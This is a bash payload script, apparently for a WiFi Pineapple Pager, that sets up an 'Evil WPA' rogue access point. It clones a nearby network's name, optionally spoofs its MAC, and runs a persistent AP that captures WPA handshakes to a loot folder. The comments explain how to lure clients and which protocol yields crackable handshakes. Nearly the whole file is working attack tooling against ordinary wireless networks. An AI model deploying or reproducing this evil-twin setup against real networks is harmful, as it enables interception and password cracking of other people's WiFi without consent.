#!/bin/bash
# Title: Evil WPA Setup
# Description: Set up Evil WPA from one menu. Clone a nearby AP's name or pick from the SSID pool, set the WPA type, passphrase, BSSID and hidden, then start a WPA AP that stays on and saves handshakes to /root/loot/handshakes/. Uses the Pager's own MAC by default; MAC spoofing is optional. Turn it off in Settings.
# Author: DaGromflomite
# Version: 1.0
# Category: interception

IFACE="wlan0wpa"
RECON_DB="file:/root/recon/recon.db?mode=ro&immutable=1"
DEFAULT_KEY="12345678"
MAX_APS=25

# ---- helpers ----
fail() { ERROR_DIALOG "$1"; LED RED 2>/dev/null; exit 1; }

# 12-hex BSSID -> colon form (recon.db stores no colons; VALIDATE_MAC needs them)
colonize() { echo "$1" | sed 's/\(..\)/\1:/g; s/:$//'; }

# Scan recon.db for strongest APs, let user pick one.
# Sets globals SEL_SSID (AP name) and SCAN_BSSID (that AP's real MAC, used only if
# the user opts into MAC-spoof). Returns: 0 ok, 1 none found, 2 cancelled.
SEL_SSID=""
SEL_BSSID=""    # colon MAC our AP will use; empty = Pager's own MAC (best practice)
SCAN_BSSID=""   # real MAC of the scanned AP (only used if user chooses to spoof it)
pick_ap_from_scan() {
    local b g s bc o i CHOSEN
    local -a OPTS MAP
    while IFS='|' read -r b g s; do
        [ -z "$b" ] && continue
        [ -z "$s" ] && continue
        bc=$(colonize "$b")
        OPTS+=("$s  [$bc ${g}dBm]")
        MAP+=("$bc|$s")
    done <<EOF
$(sqlite3 -separator '|' "$RECON_DB" "SELECT bssid,signal,CAST(ssid AS TEXT) FROM ssid WHERE type=8 AND length(ssid)>0 AND bssid IS NOT NULL GROUP BY bssid ORDER BY signal DESC LIMIT $MAX_APS;" 2>/dev/null)
EOF
    [ ${#OPTS[@]} -eq 0 ] && return 1
    CHOSEN=$(LIST_PICKER "Clone which AP?" "${OPTS[@]}" "${OPTS[0]}") || return 2
    i=0
    for o in "${OPTS[@]}"; do
        [ "$o" = "$CHOSEN" ] && break
        i=$((i + 1))
    done
    SCAN_BSSID=$(echo "${MAP[$i]}" | cut -d'|' -f1)
    SEL_SSID=$(echo "${MAP[$i]}" | cut -d'|' -f2)
    return 0
}

LED CYAN 2>/dev/null

# ---- 1) target SSID (most effective first) ----
# Cloning a nearby AP's NAME targets a network whose clients are actually present.
# We keep our OWN BSSID by default (best practice): clients associate by SSID, a
# distinct BSSID avoids a MAC collision with the real AP and looks like a roamable
# AP (triggers a fresh handshake). MAC-spoofing the real AP is an advanced option.
MODE=$(LIST_PICKER "Evil WPA Target" "Clone nearby AP name (best)" "Pick SSID from pool" "Clone nearby AP name (best)") || exit 0

case "$MODE" in
"Clone nearby AP name (best)")
    pick_ap_from_scan
    case $? in
        1) fail "No APs seen in recon yet.\nLet Recon run, then retry." ;;
        2) exit 0 ;;
    esac
    # BSSID: own MAC = best practice; spoofing this AP's MAC is advanced.
    BM=$(LIST_PICKER "BSSID" "Own MAC (best)" "Spoof this AP's MAC (adv)" "Enter manually (adv)" "Own MAC (best)") || exit 0
    case "$BM" in
    "Spoof this AP's MAC (adv)") SEL_BSSID="$SCAN_BSSID" ;;
    "Enter manually (adv)")      SEL_BSSID=$(MAC_PICKER "BSSID to use" "00:11:22:33:44:55") || exit 0 ;;
    *)                           SEL_BSSID="" ;;
    esac
    ;;
*)
    # pick SSID from the LIVE pool (re-read every launch; pool changes constantly)
    mapfile -t POOL < <(PINEAPPLE_SSID_POOL_LIST 2>/dev/null)
    [ ${#POOL[@]} -eq 0 ] && fail "SSID pool is empty.\nCollect/add SSIDs first."
    SEL_SSID=$(LIST_PICKER "Target SSID (pool)" "${POOL[@]}" "${POOL[0]}") || exit 0

    # BSSID: own MAC = best; manual is advanced. No "clone this AP" here: a pool
    # SSID has no single real AP, and pairing it with an unrelated MAC lures nobody.
    BM=$(LIST_PICKER "BSSID" "Own MAC (best)" "Enter manually (adv)" "Own MAC (best)") || exit 0
    case "$BM" in
    "Enter manually (adv)") SEL_BSSID=$(MAC_PICKER "BSSID to use" "00:11:22:33:44:55") || exit 0 ;;
    *)                      SEL_BSSID="" ;;
    esac
    ;;
esac

[ -z "$SEL_SSID" ] && fail "No SSID selected."

# ---- 2) WPA protocol (most-likely-to-work + captures handshakes first) ----
# WPA2-PSK leads: universal client support, no PMF/transition quirks, and it is the
# mode that actually yields crackable handshakes (WPA3/SAE handshakes are NOT captured).
ENC=$(LIST_PICKER "WPA protocol" "WPA2 (psk2)" "WPA2/WPA3 (sae-mixed)" "WPA3 (sae)" "WPA (psk)" "WPA2 (psk2)") || exit 0
case "$ENC" in
*sae-mixed*) ENCTYPE="sae-mixed" ;;
*psk2*)      ENCTYPE="psk2" ;;
*"(sae)"*)   ENCTYPE="sae" ;;
*"(psk)"*)   ENCTYPE="psk" ;;
*)           ENCTYPE="sae-mixed" ;;
esac

# ---- 3) passphrase (typed) ----
KEY=$(TEXT_PICKER "WPA passphrase" "$DEFAULT_KEY")
case $? in
$DUCKYSCRIPT_CANCELLED | $DUCKYSCRIPT_REJECTED | $DUCKYSCRIPT_ERROR) exit 0 ;;
esac
[ -z "$KEY" ] && KEY="$DEFAULT_KEY"
if [ ${#KEY} -lt 8 ]; then
    PROMPT "WPA key must be 8+ chars.\nUsing default ($DEFAULT_KEY)."
    KEY="$DEFAULT_KEY"
fi

# ---- 4) hidden? ----
HIDE=0
HR=$(CONFIRMATION_DIALOG "Hide the SSID?")
case "$HR" in
$DUCKYSCRIPT_USER_CONFIRMED) HIDE=1 ;;
esac

# ---- 5) confirm ----
if [ -n "$SEL_BSSID" ]; then BINFO="$SEL_BSSID (spoofed)"; else BINFO="own (Pager MAC)"; fi
if [ $HIDE -eq 1 ]; then HINFO="yes"; else HINFO="no"; fi
CR=$(CONFIRMATION_DIALOG "Start Evil WPA?\n\nSSID: $SEL_SSID\nProto: $ENCTYPE\nBSSID: $BINFO\nHidden: $HINFO")
case "$CR" in
$DUCKYSCRIPT_USER_CONFIRMED) ;;
*) LOG "Cancelled by user"; exit 0 ;;
esac

# ---- 6) apply (persistent via firmware API; survives payload exit) ----
LED AMBER 2>/dev/null
LOG "Configuring Evil WPA on $IFACE: $SEL_SSID / $ENCTYPE / BSSID=$BINFO"
if [ -n "$SEL_BSSID" ]; then
    OUT=$(WIFI_WPA_AP "$IFACE" "$SEL_SSID" "$ENCTYPE" "$KEY" "$SEL_BSSID" 2>&1); RC=$?
else
    OUT=$(WIFI_WPA_AP "$IFACE" "$SEL_SSID" "$ENCTYPE" "$KEY" 2>&1); RC=$?
fi
[ $RC -ne 0 ] && fail "WIFI_WPA_AP failed:\n$OUT"

[ $HIDE -eq 1 ] && WIFI_WPA_AP_HIDE "$IFACE" >/dev/null 2>&1

LED GREEN 2>/dev/null
VIBRATE 2>/dev/null
ALERT "Evil WPA LIVE\n\nSSID: $SEL_SSID\nBSSID: $BINFO\nProto: $ENCTYPE\n\nCapturing to:\n/root/loot/handshakes/\n\nStays on after exit.\nStop it in Settings."
exit 0
